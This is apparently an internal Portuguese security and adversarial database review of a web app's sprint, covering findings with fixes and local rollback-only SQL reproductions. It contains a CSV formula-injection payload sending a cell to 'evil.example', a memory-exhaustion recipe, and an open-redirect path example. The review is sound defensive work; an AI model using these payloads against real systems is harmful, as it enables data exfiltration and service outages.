# Revisões da Sprint 10a

## Segurança

Revisor de segurança independente, revisão **estática** (só leitura de código; nenhum banco, teste ou
servidor rodado). Escopo: `git diff f83c506..HEAD` na `feature/sprint-10a-pilot-ready` (commit
`a2c1b30`), à luz de `CLAUDE.md`, `docs/sprints/SPRINT_10_PLAN.md`,
`docs/sprints/sprint-10/CONTRACT_10A.md` e `docs/SECURITY.md`.

**Resumo:** 0 alto, 2 médios, 6 baixos. Nenhum vazamento entre academias, nenhuma escalada de papel e
nenhuma coluna proibida na exportação foram encontrados. Os dois médios devem ser corrigidos antes do
piloto: (M1) um dono ou admin derruba o processo do servidor com um CSV de 1 MB; (M2) a proteção
contra fórmula do CSV é contornável com vírgula, e o texto vem do formulário público.

### Achados

#### SEG-M1 — Leitor de CSV estoura a memória com um cabeçalho de muitas colunas (DoS do servidor)

- **Onde:** `src/lib/import/csv.ts:123-136` (`parseCsv`), chamado em
  `src/features/students/import-actions.ts:104-105` **antes** do `importTableSchema` (que limita a 100
  colunas) e antes de qualquer limite de tentativas (o do banco só roda depois do parse).
- **Problema:** `parseCsv` expande cada linha de dados para o número de colunas do cabeçalho
  (`headers.map(...)` para cada linha). Não há teto de colunas nem de registros durante o parse; o teto
  de 1 MB é de bytes, não de células.
- **Exploração:** um dono ou admin (de qualquer academia) envia um `.csv` de 1 MB cuja 1ª linha é
  ~900.000 caracteres `;` e, depois, 1.000 linhas com `a`. O cabeçalho vira ~900 mil colunas, e
  `rows` vira 1.000 arrays de 900 mil posições (~7 GB de ponteiros): o Node morre com "heap out of
  memory". Repetível à vontade (nenhum limite antes do parse). Na Vercel com Fluid compute, uma
  instância atende várias requisições ao mesmo tempo: as requisições de **outras academias** naquela
  instância caem junto. Variante mais barata: 1 MB de `\n` gera 1 milhão de registros vazios antes do
  filtro (~100 MB por requisição).
- **Correção:** no próprio `parseCsvRecords`, parar com `CsvError` ao passar de 100 campos num
  registro, de 2.000 caracteres num campo e de `CSV_MAX_ROWS + 1` registros não vazios (contar durante
  a leitura, não depois); só então montar `rows`. Teste unitário com o cabeçalho de 900 mil colunas.

#### SEG-M2 — Injeção de fórmula no CSV contornável com vírgula (Excel em outra localidade)

- **Onde:** `src/lib/export/csv.ts:15` e `:37` (`csvCell`); afeta todos os CSVs da exportação
  (`src/lib/export/academy.ts`), o resultado e o modelo da importação.
- **Problema:** o apóstrofo só protege o **começo** da célula, e a célula só vai entre aspas se tiver
  `;`, aspas ou quebra de linha. Uma célula com vírgula sai sem aspas. O Excel configurado em inglês
  (ou qualquer localidade com `,` de separador de lista) abre o `.csv` separando por vírgula: o texto
  depois da vírgula vira uma célula nova, sem o apóstrofo.
- **Exploração:** sem login, alguém manda pelo site público da academia (`/a/<slug>/interesse`) um
  interessado com o nome `Ana,=HYPERLINK("https://evil.example/?x="&A1,"Clique aqui")` (o esquema do
  formulário aceita vírgula e `=` no nome e na mensagem). O dono exporta os dados; quem abre
  `interessados.csv` num Excel em inglês (o contador, um sócio, o próprio dono com o Windows em
  inglês) vê uma célula de fórmula ativa. O LEIAME promete o contrário ("ganhou um apóstrofo").
- **Correção:** pôr entre aspas também toda célula que tenha `,` (e, por garantia, `\t`), além de `;`,
  aspas e quebras: entre aspas, a célula fica inteira nas duas localidades e começa pelo apóstrofo ou
  por texto. Teste com `a,=1+1` conferindo que a linha não tem `=` logo depois de um separador fora de
  aspas.

#### SEG-B1 — Duas gravações simultâneas da mesma planilha criam alunos duplicados

- **Onde:** `supabase/migrations/20261231000100_pilot_readiness.sql:335` (o conjunto `v_seen` dos
  alunos que já existem é lido) **antes** de `:342` (`for update` no contador da academia).
- **Problema:** em READ COMMITTED, a segunda transação calcula `v_seen` antes de esperar a trava; quando
  a primeira confirma, a segunda segue com a lista velha e grava as mesmas pessoas de novo. Quebra a
  garantia do contrato ("duplicado pulado, nunca sobrescrito", D-S10-5).
- **Cenário:** no dia do piloto, o dono e o admin importam a mesma planilha ao mesmo tempo, ou a pessoa
  repete a importação de 1.000 linhas numa segunda aba porque a primeira demorou. Resultado: todos os
  alunos em dobro, menores com responsáveis em dobro (dado pessoal de menor duplicado, limpeza manual).
- **Correção:** mover o `select ... for update` do contador para antes da leitura de `v_seen` (na
  gravação); a prévia continua sem trava.

#### SEG-B2 — A importação declara todo responsável como "responsável legal", sem a pessoa atestar

- **Onde:** `supabase/migrations/20261231000100_pilot_readiness.sql:453` (`is_legal_guardian` sempre
  `true`).
- **Problema:** no cadastro manual e na conversão do CRM, marcar "responsável legal" é uma escolha
  explícita, e é ela que libera o menor como **ativo** (D-S2-4). Na importação, qualquer linha com nome
  e contato de responsável vira responsável legal, mesmo com parentesco `Avó/Avô` ou `Outro`. O
  contrato pede isso ("como `create_and_link_guardian`"), então não é desvio de implementação: é um
  risco de produto/LGPD a confirmar com o fundador.
- **Cenário:** a planilha do mestre tem a coluna "Responsável" com o nome do tio que leva a criança ao
  treino. O menor entra ativo, e o tio passa a poder ser convidado ao portal como responsável legal
  daquela criança, sem que ninguém tenha afirmado isso.
- **Correção sugerida:** uma caixa na prévia ("Os responsáveis da planilha são os responsáveis legais
  dos menores") que vira um parâmetro da função; sem ela, `is_legal_guardian = false` e o menor entra
  inativo. Ou aceitar o risco registrando em `docs/DECISIONS.md`.

#### SEG-B3 — Limite de corpo das Server Actions subiu para 3 MB em todas as ações

- **Onde:** `next.config.ts:24` (`experimental.serverActions.bodySizeLimit: "3mb"`).
- **Problema:** o limite é global: vale também para as ações sem login (entrar, cadastro, esqueci a
  senha) e para todas as outras. O Next lê e decodifica o corpo antes de a ação conferir o próprio teto.
- **Cenário:** sem login, um script manda em paralelo POSTs de 3 MB para a ação de login; cada um custa
  ~3x mais memória e CPU de parse do que antes. Amplificação modesta, mas gratuita.
- **Correção:** aceitar e registrar, ou (melhor) receber a planilha por um Route Handler próprio da
  importação com teto por rota e voltar as Server Actions para 1 MB. O JSON da confirmação poderia ir
  comprimido ou, mais simples, a confirmação poderia reenviar o arquivo em vez das linhas.

#### SEG-B4 — Janela fixa permite o dobro no virar da hora; só tentativas bem-sucedidas contam

- **Onde:** `supabase/migrations/20261231000100_pilot_readiness.sql:74-83` (`consume_rate_limit`).
- **Problema:** (a) janela fixa: 3 exportações às 10:59 e mais 3 às 11:00 passam (6 em um minuto);
  (b) o `raise` de qualquer erro **depois** do consumo desfaz o incremento, então chamadas que falham no
  fim (por exemplo, uma gravação de importação de 1.000 linhas que estoura uma restrição) não contam e
  podem ser repetidas sem limite, cada uma com o custo inteiro no banco.
- **Cenário:** um admin repete uma gravação pesada que sempre termina em erro; nenhuma conta no balde.
- **Correção:** aceitável para o piloto (documentar). Se quiser fechar: janela deslizante simples (duas
  janelas ponderadas) e, para a gravação, consumir numa transação autônoma ou contar também as falhas.

#### SEG-B5 — CSP sem relatório e com um interruptor por variável de ambiente

- **Onde:** `src/lib/http/csp.ts:71-101`, `src/proxy.ts:149`.
- **Problema:** a política não tem `report-to`/`report-uri`, então nenhuma violação em produção é vista;
  e `CSP_MODE=report-only` troca a política inteira por só-relatório, que sem endpoint de relatório
  equivale a **nenhuma** proteção.
- **Cenário:** alguém liga `CSP_MODE=report-only` na Vercel para investigar um script bloqueado e
  esquece; o app fica sem CSP em produção, em silêncio.
- **Correção:** um endpoint mínimo de relatório (Route Handler que só registra diretiva e URL bloqueada,
  sem dado pessoal) e, no build de produção, avisar ou recusar `CSP_MODE=report-only` fora de uma
  janela controlada. Atualizar `docs/SECURITY.md:231`, que ainda diz que a CSP "ainda não definida".

#### SEG-B6 — `backup-local.mjs` monta a linha de comando sem aspas no Windows

- **Onde:** `scripts/backup-local.mjs:24-29` (`execFileSync("npx", [... "-f", dataFile], { shell: true })`
  no Windows).
- **Problema:** com `shell: true`, o Node junta os argumentos com espaço e entrega ao `cmd.exe` sem
  aspas. O caminho vem de `process.argv[2]` ou do diretório do repositório.
- **Cenário:** o repositório numa pasta com espaço (`C:\Users\Maria Clara\beltflow`): o dump com dados
  pessoais vai para um arquivo `C:\Users\Maria` (fora de `backups/` e do `.gitignore`), e o script
  falha depois. Um caminho com `&` executaria o resto como comando (autoinjeção local, baixo risco).
- **Correção:** chamar `npx.cmd` (ou `process.execPath` com o `supabase` de `node_modules/.bin`) sem
  `shell`, ou pôr `dataFile` entre aspas e recusar caminhos com `"&|<>^%`. O `restore-local.mjs` passa
  só argumentos fixos e não tem o problema.

### O que foi conferido e está correto

**Importação de alunos**
- A academia vem só do slug (`requireAcademy`); nenhum campo do formulário, do arquivo ou do JSON tem
  `academy_id`. `import_students` usa `private.require_role` (dono e admin **com** o guarda da academia
  suspensa), tanto na prévia quanto na gravação; a tela e o layout dão 404 para os outros papéis.
- A prévia (`p_commit = false`) não grava aluno, responsável, vínculo, evento nem `student_imports`: só o
  contador do limite. Todos os `insert` estão dentro de `if v_commit`.
- A gravação revalida **tudo** no banco a partir das linhas que voltam do navegador (nome 2–120, data
  ISO real ≥ 1900 e não futura, e-mail, telefone 10–13 dígitos, situação só `active`/`experimental`,
  faixa e parentesco pelos enums, grau 0–10 só com faixa, responsável completo); adulterar as linhas
  entre a prévia e a confirmação só produz linhas `error`. Chaves desconhecidas são descartadas no Zod e
  ignoradas no banco. A ciência dos dados é a versão do servidor (`DATA_NOTICE_VERSION`).
- Limites: 1 MB no arquivo (conferido duas vezes), 1.000 linhas (no leitor, no Zod e no banco), 100
  colunas e 2.000 caracteres por célula no Zod, 2,5 milhões de caracteres no JSON. Aspas sem fechar
  viram um campo só e são recusadas pelo Zod; o BOM é removido; Windows-1252 cai no segundo decodificador.
  A falha é só a ordem (SEG-M1).
- Regra do menor (D-S2-4): menor sem responsável entra **inativo** (mais estrito que `create_student`);
  responsável pela metade vira erro; adulto ignora as colunas de responsável. Ver SEG-B2.
- Erro do banco nunca sai cru: `dbErrorKey`/`translateDbError` com lista fechada; erro por linha
  traduzido no servidor.

**Exportação**
- Só o dono (`require_unguarded_role` com `owner`, conferido também em `can.exportAcademyData` e no
  layout); membro com vínculo suspenso ou removido é recusado (`actor_role` exige `status = 'active'`).
  Funciona na suspensa, como D-S10-3 manda.
- Todas as subconsultas e junções filtram `academy_id = p_academy_id` (inclusive `student_ranks`,
  `instructors`, `membership_plans`, `belt_levels`, `belt_systems`, aulas e alunos das presenças).
- Nenhuma coluna proibida: sem `photo_path`, `profile_id`, `token_hash`, IP/HMAC dos interessados,
  `*_by`, auth ou snapshots; a segunda trava (`FORBIDDEN_COLUMN`) também filtra objetos aninhados.
- CSRF: só POST, `fromThisSite` (Origin contra o host; `Origin: null` recusa) depois do
  `requireAcademy`; GET só redireciona. Os cookies do Supabase são `SameSite=Lax`.
- Cabeçalhos: `no-store`, `nosniff`, `Content-Disposition` com o slug do banco (CHECK
  `^[a-z0-9](?:[a-z0-9-]{1,46}[a-z0-9])$`, sem aspas nem CRLF possíveis) e nomes fixos dentro do ZIP.
  `?erro=` só aceita chaves da lista fechada.
- Limite de 3 por hora por academia, registrado em `data_exports` (imutável, auditado).

**Fale com a BeltFlow e primeiros passos**
- `support_messages` sem grant nem policy: leitura só por `my_support_messages` (autor, papel ativo na
  academia, filtro `author_id = auth.uid()`) e `platform_support_messages` (só `platform_admins`);
  mudar a situação também só a plataforma. A página `/platform/messages` exige login e
  `isPlatformAdmin` (404 para os outros).
- `page_path` no app vem do `x-beltflow-pathname`, que o proxy sempre sobrescreve, sem query; o banco
  confere o formato (`^/[^?#[:space:]]*$`, até 200). Observação: por RPC direta o próprio autor pode
  escolher o caminho, mas só o da própria mensagem e só no formato aceito (sem impacto).
- Texto livre (corpo, caminho, nome) é renderizado como texto pelo React em todas as telas; nenhum
  `dangerouslySetInnerHTML`, `innerHTML` ou `eval` no diff. Os links de filtro usam `URLSearchParams`.
- Limites: corpo 1–2.000 no Zod e no banco, 10 por hora por pessoa.
- `academy_onboarding` e `dismiss_onboarding`: dono e admin, a dispensa grava `auth.uid()`; a policy de
  `onboarding_dismissals` só mostra a linha da própria pessoa.

**CSP**
- Nonce de 16 bytes de `crypto.getRandomValues` por requisição; `x-nonce` e a CSP do cabeçalho da
  requisição são sempre sobrescritos no proxy (e `content-security-policy-report-only` do cliente é
  apagado); `NextResponse.next({ request })` repassa os cabeçalhos. Produção: `script-src 'self'
  'nonce-…' 'strict-dynamic'` sem `unsafe-eval`/`unsafe-inline`, `object-src 'none'`, `base-uri 'self'`,
  `form-action 'self'`, `frame-ancestors 'none'` (coerente com o `X-Frame-Options: DENY` do
  `next.config.ts`; nenhum cabeçalho duplicado ou conflitante). `force-dynamic` no layout raiz garante o
  nonce em toda página; o Zod `jitless` evita o `Function("")`.
- `style-src 'unsafe-inline'`: aceitável; sem injeção de HTML (React escapa tudo), não há como injetar
  `<style>`; o risco residual (exfiltração por seletor CSS) depende de uma injeção que não existe hoje.
- Sem CSP: só os PDFs e o ZIP (`isFileRoute`, regex ancorada); são gerados pelo servidor, com
  `nosniff`, e não são HTML.

**Limite de tentativas e convites**
- `private.action_rate_limits` sem grant (nem `service_role`); `consume_rate_limit` só por funções
  `SECURITY DEFINER` com `search_path = ''`; upsert atômico (`on conflict do update ... returning`), sem
  corrida; chaves certas (academia para importar, exportar e convites; pessoa para mensagens).
- `create_invitation` e `create_portal_invitation`: comparei com
  `20261230000200_academy_write_guard.sql` e `20261226000300_portal_review_fixes.sql`; o corpo é
  idêntico, só com o consumo do limite depois da checagem de papel e do guarda. Os grants ficam
  (`create or replace`). `audit_action_text` também é idêntico ao de `20261226000100_portal.sql` mais
  os dois casos novos.
- As funções novas perdem `execute` de `public`/`anon` uma a uma; o `public_site` do `anon` não é tocado.

**Erros e scripts**
- `onRequestError` só registra digest, método, rota (o arquivo, não o caminho concreto), tipo, nome da
  classe e o slug da academia, cada um filtrado por regex; nunca a mensagem, a pilha, a query, o corpo,
  cabeçalhos ou cookies. A tela mostra só o digest validado. Observação: o próprio Next continua
  escrevendo o erro completo no log do servidor; hoje as mensagens lançadas pelo código são constantes
  (nenhum `throw` de erro bruto do banco), mas isso precisa continuar assim.
- `backup-local`/`restore-local`: o CLI instalado (`supabase` 3.x) faz `db dump` e `db reset` no banco
  **local** por padrão (nuvem só com `--remote`); `psql` roda por `execFileSync` sem shell e só no
  container local; `restore` exige `--yes` e a mesma migration; `/backups/` está no `.gitignore`.

### Notas fora de segurança (para a revisão de código)
- A mensagem `import_enrolled_on_invalid` diz "nem no futuro", mas o banco só recusa data de matrícula
  antes do nascimento.
- A importação cria um responsável novo mesmo quando a academia já tem um com o mesmo e-mail (a
  deduplicação é só dentro do arquivo).

## Banco (adversarial)

Revisor adversarial do banco, independente, em 21/12/2026, na `feature/sprint-10a-pilot-ready` (`e8fccda`).
Leitura de `CLAUDE.md`, `SPRINT_10_PLAN.md`, `CONTRACT_10A.md` (seção 1), da migration
`20261231000100_pilot_readiness.sql` (a única nova a partir de `20261231`), de `40`, `42`, `43` e `44`
do pgTAP, da seção 10a de `docs/DATABASE.md` e da seção "Segurança" acima. **Ataques executados no
banco local** (`supabase_db_beltflow`), sempre em transação terminada em `ROLLBACK`; a concorrência
foi testada com duas sessões `psql` em paralelo, também com `ROLLBACK` nas duas. No fim, conferi que
não ficou nada: 0 usuários `bda.%`, 0 academias `bda-%`, 0 alunos de teste, 0 linhas de limite, de
importação, de mensagem ou de Histórico das academias sintéticas, nenhuma sessão presa em transação.

**Resumo:** 0 alto, 1 médio, 7 baixos. Nenhum vazamento entre academias, nenhuma escalada de papel,
nenhuma coluna proibida na exportação, nenhum grant a mais. O médio (BD-M1) desmente uma garantia da
revisão de segurança ("adulterar as linhas só produz linhas `error`"): há linhas que a prévia aprova e
que derrubam a gravação inteira com o erro cru do CHECK. O SEG-B1 (corrida de duas gravações) é
**parcialmente refutado** com evidência (BD-B1).

### Preparação usada nas reproduções

Todas as reproduções abaixo começam com este bloco (superusuário `postgres`, dentro de `begin`) e
terminam com `rollback;`. `pg_temp.as_(uuid)` faz o mesmo que `tests.authenticate_as` dos testes.

```sql
begin;
insert into auth.users (instance_id, id, aud, role, email, encrypted_password, email_confirmed_at,
                        raw_app_meta_data, raw_user_meta_data, created_at, updated_at)
select '00000000-0000-0000-0000-000000000000', v.id::uuid, 'authenticated', 'authenticated', v.e, '', now(),
       '{}', jsonb_build_object('full_name', v.e), now(), now()
from (values ('a1111111-1111-4111-8111-111111111111', 'bda.dono.a@beltflow.test'),
             ('a2222222-2222-4222-8222-222222222222', 'bda.admin.a@beltflow.test'),
             ('a5555555-5555-4555-8555-555555555555', 'bda.dono.b@beltflow.test'),
             ('a9999999-9999-4999-8999-999999999999', 'bda.plat@beltflow.test')) v(id, e);
insert into public.platform_admins (user_id) values ('a9999999-9999-4999-8999-999999999999');
insert into public.academies (id, name, slug) values
  ('aaaaaaaa-0000-4aaa-8aaa-aaaaaaaaaaaa', 'BDA A', 'bda-a'), ('bbbbbbbb-0000-4bbb-8bbb-bbbbbbbbbbbb', 'BDA B', 'bda-b');
insert into public.academy_memberships (academy_id, user_id, role) values
  ('aaaaaaaa-0000-4aaa-8aaa-aaaaaaaaaaaa', 'a1111111-1111-4111-8111-111111111111', 'owner'),
  ('aaaaaaaa-0000-4aaa-8aaa-aaaaaaaaaaaa', 'a2222222-2222-4222-8222-222222222222', 'admin'),
  ('bbbbbbbb-0000-4bbb-8bbb-bbbbbbbbbbbb', 'a5555555-5555-4555-8555-555555555555', 'owner');
create function pg_temp.as_(p uuid) returns void language plpgsql as $$ begin
  perform set_config('role', 'authenticated', true);
  perform set_config('request.jwt.claims', json_build_object('sub', p, 'role', 'authenticated')::text, true);
end $$;
-- A = 'aaaaaaaa-0000-4aaa-8aaa-aaaaaaaaaaaa'; dono A = 'a1111111-…'; dono B = 'a5555555-…'
```

### Achados

#### BD-M1 — Espaço "estranho" nas pontas do nome: a prévia diz `create` e a gravação aborta tudo com erro cru

- **Onde:** `20261231000100_pilot_readiness.sql:356` e `:392` (`regexp_replace(btrim(...), '\s+', ' ', 'g')`).
- **Problema:** a função apara (`btrim`, que só tira o espaço ASCII) **antes** de colapsar `\s+` em um
  espaço. Um caractere que o `\s` do Postgres reconhece e o `btrim` não (tab, quebra de linha, NBSP
  U+00A0, U+001C a U+001F, U+0085…) vira um espaço **na ponta** depois do colapso. A validação conta
  esse espaço (`" a "` tem 3 caracteres e passa no mínimo de 2), mas o CHECK
  `students_full_name_check` / `guardians_full_name_check` mede `btrim(full_name)` (1 caractere) e
  recusa. Resultado: a prévia aprova a linha, a gravação levanta `23514` no meio do laço e desfaz a
  importação **inteira** (1.000 linhas), com um erro que não está na lista de `src/lib/errors.ts` (a
  tela mostra o genérico, sem dizer qual linha). O app não protege por completo: `trim()` e `\s` do
  JavaScript não tiram U+001C a U+001F nem U+0085, que o `\s` do Postgres colapsa (conferido:
  `select chr(28) ~ '\s'` é verdadeiro). O mesmo defeito faz a chave de duplicado divergir para nomes
  já gravados com tab na ponta (`search_name` aparado antes do colapso).
- **Reprodução:**
  ```sql
  -- (preparação acima)
  select pg_temp.as_('a1111111-1111-4111-8111-111111111111');
  select * from public.import_students('aaaaaaaa-0000-4aaa-8aaa-aaaaaaaaaaaa',
    jsonb_build_array(jsonb_build_object('full_name', E'\u001ca\u001c', 'birth_date', '1990-01-01')), 'v1', false);
  --  1 | create          (a prévia aprova)
  select * from public.import_students('aaaaaaaa-0000-4aaa-8aaa-aaaaaaaaaaaa',
    jsonb_build_array(jsonb_build_object('full_name', 'Ana Boa', 'birth_date', '1991-01-01'),
                      jsonb_build_object('full_name', E'\ta\t', 'birth_date', '1990-01-01')), 'v1', true);
  -- ERROR: new row for relation "students" violates check constraint "students_full_name_check"
  -- (o mesmo com 'guardian_full_name' = E'\nb\n' num menor: "guardians_full_name_check"; e com NBSP)
  rollback;
  ```
- **Observado:** prévia `create`; gravação `23514` e nada gravado. 25 gravações seguidas de 999 linhas
  boas + 1 linha assim custaram ~0,36 s cada e **nenhuma** contou no balde `student_import` (o erro
  desfaz o contador; é o SEG-B4(b) com um gatilho concreto e alcançável pelo arquivo).
- **Correção:** colapsar primeiro e aparar depois, para aluno e responsável:
  `v_name := btrim(regexp_replace(coalesce(v_row ->> 'full_name', ''), '\s+', ' ', 'g'));` (idem
  `v_g_name`), e a mesma ordem em `private.import_name_key` e na leitura de `v_seen`
  (`btrim(regexp_replace(s.search_name, '\s+', ' ', 'g'))`). Teste pgTAP com tab, NBSP e U+001C nas
  pontas, conferindo prévia = gravação.

#### BD-B1 — SEG-B1 parcialmente refutado: a corrida só existe na virada da janela do limite

- **Onde:** `:328` (`consume_rate_limit('student_import', academia, …)`) roda **antes** de `:335` (`v_seen`).
- **Evidência:** o upsert do contador trava a linha `(student_import, academia, janela)`. A segunda
  gravação da mesma academia espera nessa linha (`wait_event = transactionid`) **antes** de ler
  `v_seen`; quando a primeira confirma, a função (volátil, READ COMMITTED, um snapshot por comando)
  lê `v_seen` já com os alunos novos e devolve `duplicate`. Teste com duas sessões, as duas com
  `ROLLBACK`, na Academia Começo do seed:
  ```sql
  -- sessão 1 (segura a linha do limite, como uma gravação em andamento)
  begin;
  insert into private.action_rate_limits as r (bucket, key, window_start, count)
  values ('student_import', 'd0000000-0000-4000-8000-0000000000a1', private.rate_limit_window(interval '1 hour'), 1)
  on conflict (bucket, key, window_start) do update set count = r.count + 1;
  select pg_sleep(4); rollback;
  -- sessão 2 (1 s depois): gravação da dona da Começo
  begin;
  select set_config('role', 'authenticated', true),
         set_config('request.jwt.claims', '{"sub":"b0000000-0000-4000-8000-0000000000a1","role":"authenticated"}', true);
  select outcome, count(*) from public.import_students('d0000000-0000-4000-8000-0000000000a1',
    '[{"full_name":"Corrida Um","birth_date":"1990-01-01"}]'::jsonb, 'v1', true) group by 1;
  rollback;
  ```
  **Observado:** a sessão 2 esperou 2,9 s na linha do limite (com duas gravações reais, 4,5 s).
- **O que sobra:** `rate_limit_window` usa `now()`, que é o início da **transação**. Se a primeira
  gravação começou às 10:59:59 e a segunda às 11:00:00, as janelas diferem, não há conflito, e a
  corrida do SEG-B1 volta (só quando a primeira foi a primeira gravação da janela dela; se ela
  atualizou uma linha já existente, o `delete` das janelas velhas da segunda espera por ela). Janela
  de ~1 s por hora: baixo. A proteção também é **acidental** (depende da ordem limite → `v_seen`).
- **Correção:** tornar explícito: na gravação, `select … from academy_counters … for update` (ou
  `pg_advisory_xact_lock(hashtext('student_import'), hashtext(p_academy_id::text))`) antes de ler
  `v_seen`, com um comentário; e um teste de catálogo que prenda a ordem no `prosrc`.

#### BD-B2 — A exportação não escala: 400 mil presenças estouram o `statement_timeout`, e a falha não conta

- **Onde:** `export_academy_data` (um único `jsonb_build_object` com tudo).
- **Reprodução:** (preparação acima) com `session_replication_role = replica` só para encher rápido:
  400 alunos, 1 turma, 1.000 aulas e 400.000 presenças na A; depois
  `select pg_temp.as_('a1111111-…'); set local statement_timeout = '8s';` (o valor do papel
  `authenticated`) e `select octet_length(public.export_academy_data('aaaaaaaa-…')::text);` → `rollback`.
- **Observado:** `canceling statement due to statement timeout` em 8,0 s. O `DATABASE.md` mede 50.000
  presenças em ~1,1 s (22 MB); a conta linear põe o limite perto de 350 mil presenças (uma academia de
  200 alunos com 2,5 treinos por semana chega lá em ~13 anos), e o teto absoluto do `jsonb` (256 MB)
  perto de 550 mil. O cancelamento desfaz o consumo de `data_export` e a linha de `data_exports`: o dono
  de uma academia grande pode repetir sem limite, 8 s de CPU do banco compartilhado por chamada, e
  **nunca** consegue exportar (D-S10-3 promete o dado).
- **Correção:** aceitável no piloto; antes de academias grandes, exportar por assunto (uma chamada por
  arquivo, presenças em páginas por ano) ou `alter function … set statement_timeout = '60s'` com a
  tela avisando; e consumir o limite fora da transação que pode falhar.

#### BD-B3 — `import_students` não tem teto de bytes: cada campo passa por `regexp_replace` antes de ser validado

- **Onde:** `:356-365` e `:392-396` (todos os campos são normalizados antes de qualquer checagem de tamanho).
- **Reprodução:** (preparação acima)
  ```sql
  create temp table huge2 as select jsonb_agg(jsonb_build_object('full_name', repeat('a ', 1000000),
    'birth_date', '1990-01-01')) rows from generate_series(1, 50);
  grant select on huge2 to authenticated;
  select pg_temp.as_('a1111111-1111-4111-8111-111111111111');
  select outcome, error_key, count(*) from public.import_students('aaaaaaaa-0000-4aaa-8aaa-aaaaaaaaaaaa',
    (select rows from huge2), 'v1', false) group by 1, 2;
  rollback;
  ```
- **Observado:** 50 linhas com nome de 2 MB: 17,3 s numa **prévia** (todas `import_name_invalid`);
  1.000 linhas com 6 campos de 20 KB: 7,7 s. Pelo app não chega lá (Zod: 2.000 caracteres por célula
  e 2,5 milhões no JSON), mas a RPC é chamável direto pelo PostgREST com o JWT de qualquer dono ou
  admin. Pela API o `statement_timeout` de 8 s corta, e o corte desfaz o consumo de
  `student_import_preview`: chamadas repetidas de ~8 s, sem limite, enquanto o gateway aceitar o corpo.
- **Correção:** no começo da função, `if octet_length(p_rows::text) > 3000000 then raise exception
  'import_too_large'`; e `left(v_row ->> 'campo', 500)` (ou recusar a linha se passar de 2.000) antes
  do `regexp_replace`.

#### BD-B4 — Tipos JSON e entrada da API direta aceitos sem conferência

- **Reprodução:** (preparação acima, como o dono da A, `p_commit = false`)
  `full_name` = `{"x":"yy"}` → `create` com o nome `{"x": "yy"}`; `full_name` = `["Ana","Bia"]` →
  `create`; `full_name` = `12345` → `create`; `phone` = `abc1234567890xyz` → `create` (as letras são
  apagadas e sobra `1234567890`); `p_notice_version` = `v999` na gravação → aceito (qualquer versão no
  formato do CHECK). Linhas que não são objeto (`"texto"`, `null`, `true`, um array aninhado) viram
  `import_name_invalid`, como esperado; chave JSON repetida fica com o último valor.
- **Impacto:** baixo. O Zod do app aceita `string | number` por célula e as linhas normalizadas voltam
  do navegador na confirmação, então um número no nome passa também pelo app adulterado. A versão
  livre é igual em `create_student` (o servidor do app é quem fixa a versão).
- **Correção:** recusar (`error`) campo cujo `jsonb_typeof` não seja `string` ou `null` (o grau pode
  ser `number`); recusar telefone com letras (`v_phone_raw ~ '[A-Za-z]'`); opcional: conferir
  `p_notice_version` contra uma tabela/constante da versão em vigor.

#### BD-B5 — SEG-B2 confirmado no banco, com um efeito a mais: o "responsável" vira o destino das Ações

- **Onde:** `:453-454` (`is_legal_guardian = true` sempre, parentesco padrão `legal_guardian`).
- **Reprodução:** (preparação acima) importar um menor com
  `guardian_relationship = 'other'` e outro com `'grandparent'`, `p_commit = true`; depois
  `select private.has_legal_guardian(id), status from public.students where full_name like 'Filho%'`.
- **Observado:** os dois `active`, `has_legal_guardian = true`, vínculo `verified_at` nulo.
  Atenuante que o SEG-B2 não cita: o portal do responsável exige `verified_at` (confirmação da equipe,
  `20261226000300_portal_review_fixes.sql:57`), então o tio não vê o portal sem alguém confirmar.
  Agravante: as Ações (Sprint 08a) escolhem o contato do menor **só** por `is_legal_guardian`, sem
  `verified_at` (`20261228000100_actions.sql:487` e `20261228000400_actions_review_fixes.sql:234`):
  as mensagens de falta e de mensalidade atrasada do menor são sugeridas para o WhatsApp desse "Outro"
  desde o primeiro dia. Notar também que `create_and_link_guardian` tem o mesmo padrão
  (`coalesce(p_is_legal, true)`); a diferença é que a tela pergunta.
- **Correção:** a do SEG-B2 (caixa na prévia que vira parâmetro; sem ela, `is_legal_guardian` só quando
  o parentesco for `mother`, `father` ou `legal_guardian`, e os demais entram não legais com o menor
  inativo), ou a decisão registrada em `docs/DECISIONS.md` citando o efeito nas Ações.

#### BD-B6 — O responsável que já existe na academia é duplicado a cada importação

- **Reprodução:** (preparação acima) `insert into public.guardians (academy_id, full_name, phone) values
  ('aaaaaaaa-…', 'Mãe Existente', '11988887777');` e importar três irmãos com `Mãe Existente` /
  `MAE EXISTENTE` e o telefone `(11) 98888-7777` (o terceiro com e-mail também).
- **Observado:** três fichas de responsável com o mesmo nome e telefone (a já existente sem vínculo
  nenhum, uma com dois filhos e outra com o terceiro). A deduplicação é só dentro do arquivo e só
  quando nome, e-mail **e** telefone batem. Dado pessoal duplicado (minimização, LGPD), e cada ficha
  precisa de convite e confirmação próprios no portal. Uma reimportação para incluir um irmão novo
  cria mais uma.
- **Correção:** procurar primeiro um responsável da academia com o mesmo telefone (ou e-mail) e nome
  normalizado e reutilizá-lo; na prévia, um resultado próprio (`create_link_existing_guardian`) para a
  pessoa ver.

#### BD-B7 — Mensagem para a BeltFlow: caminho protocol-relative e texto só de quebras de linha

- **Reprodução:** (preparação acima, como o dono da A)
  `select public.send_support_message('aaaaaaaa-…', 'question', 'oi', '//evil.example/x');` e
  `select public.send_support_message('aaaaaaaa-…', 'question', E'\n\n\t', null);` → as duas gravam.
- **Impacto:** nenhum hoje (`/platform/messages` mostra `page_path` como texto, sem link; o React
  escapa). Se um dia virar link, `//evil.example` é um redirecionamento para fora no painel da
  plataforma. O texto "vazio" só polui a caixa (o `btrim` só tira espaço ASCII; limite de 10/h por pessoa).
- **Correção:** CHECK e função com `^/(?!/)[^?#[:space:]]*$` (ou `^/([^/?#[:space:]][^?#[:space:]]*)?$`)
  e `btrim(p_body, E' \t\r\n')` antes de medir.

### O que foi conferido e está correto (com teste executado)

- **Papéis e isolamento de `import_students`:** professor, financeiro, dono da B na A, admin com vínculo
  `removed`, administrador da plataforma (não é membro), academia inexistente → `forbidden`; suspensa →
  `academy_suspended` (inclusive a prévia); `anon` → `permission denied`. Nenhuma recusa gravou aluno.
- **Prévia não grava:** nenhum `insert` fora de `if v_commit`; `p_commit` nulo é prévia.
- **Limites de entrada:** `p_rows` escalar, `null`, objeto ou lista vazia → `import_empty`; 1.001 →
  `import_too_many_rows`; versão com espaço é aparada, `V1` (maiúscula) → `data_notice_required`; grau
  `2.0` e `11` → erro; datas `1990-02-30`, `01/02/1990`, `0001-01-01` e `1990-01-01T00:00` → erro.
